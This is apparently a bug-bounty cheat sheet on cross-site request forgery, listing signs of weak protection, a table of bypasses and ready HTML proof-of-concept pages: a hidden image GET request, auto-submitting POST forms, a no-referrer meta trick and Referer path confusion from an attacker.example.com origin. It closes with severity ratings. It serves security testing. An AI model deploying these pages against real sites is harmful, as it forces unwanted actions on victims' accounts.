# CSRF Bypass Techniques and Common Vulnerable Functionalities

## Indicators

- State-changing GET endpoints (`?delete=`, `?action=`, `?move=`)
- POST without hidden token field (`csrf_token`, `_token`, `authenticity_token`)
- Session cookies lack `SameSite=Strict` or `SameSite=Lax`
- `Referer` header only protection with substring matching
- `X-Requested-With` treated as complete CSRF mitigation

## Bypass Vectors

| Protection | Bypass |
|---|---|
| Token in form body | Reuse valid token from another session; test if validated at all |
| Referer check (substring) | Host at `attacker.example.com/target.example.com/csrf.html` |
| Referer check (any presence) | Remove with `<meta name="referrer" content="no-referrer">` |
| Custom header only | Not bypassable cross-origin; report as informational |
| SameSite=Lax + GET | Top-level navigation (`<a href>`) or redirect chain |

---

## GET-Based CSRF (Zero Interaction)

```html
<img src="https://target.example.com/action?param=value" width="0" height="0">
```

Example vulnerable endpoint:
```
GET /cart?page=wishlist&move_all=true&w_id=1337&public_cid=31337
Cookie: session=<victim_session>
```

## POST-Based CSRF

```html
<html>
<body onload="document.forms[0].submit()">
  <form method="POST" action="https://target.example.com/action">
    <input type="hidden" name="param" value="attacker_value">
  </form>
</body>
</html>
```

## Referer Bypass — No-Referrer Meta

```html
<html>
<head>
  <meta name="referrer" content="no-referrer">
</head>
<body onload="document.forms[0].submit()">
  <form method="POST" action="https://target.example.com/action">
    <input type="hidden" name="param" value="attacker_value">
  </form>
</body>
</html>
```

## Referer Bypass — Path Confusion

Host CSRF at:
```
https://attacker.example.com/target.example.com/csrf.html
```
`Referer` = `https://attacker.example.com/target.example.com/csrf.html` — naive substring check passes.

---

## Validation

**CONFIRM:** Remove or invalidate token in Caido Replay. Action executes → CSRF confirmed.
**EXPLOIT:** Host PoC on attacker origin. Load with victim session. Verify action executes.

## Key Takeaways

- GET-based = most severe — zero interaction; P2 high-end if destructive
- Substring Referer = as dangerous as no check
- `X-Requested-With` alone is not valid CSRF mitigation
- SameSite=Lax mitigates POST but not GET-based state changes via top-level navigation
- Impact: non-sensitive state change → P3; account settings → P2; password/email/fund transfer/deletion → P2 critical
